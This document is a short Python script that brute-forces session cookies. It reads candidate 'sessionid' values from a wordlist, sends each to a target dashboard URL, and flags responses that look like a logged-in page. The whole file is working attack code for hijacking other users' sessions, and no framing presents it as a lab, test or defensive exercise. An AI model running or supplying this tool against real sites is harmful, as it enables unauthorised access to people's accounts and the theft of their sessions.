import requests
 
TARGET_URL = "https://example.com/dashboard"
COOKIE_NAME = "sessionid"
WORDLIST = "cookies.txt"
 
def check_cookie(value):
    cookies = {COOKIE_NAME: value}
    try:
        r = requests.get(TARGET_URL, cookies=cookies, timeout=5)
        return r.status_code, len(r.text), r.text
    except Exception as e:
        return None, None, str(e)
 
def main():
    with open(WORDLIST, "r") as f:
        for line in f:
            cookie_val = line.strip()
            print(f"[+] Trying: {cookie_val}")
 
            status, length, body = check_cookie(cookie_val)
 
            # Basic heuristic: response is different → maybe valid
            if status == 200 and length > 2000:
                print(f"[!] Possible valid cookie → {cookie_val}")
                print(f"[!] Response length: {length}")
                print("-" * 40)
 
if __name__ == "__main__":
    main()
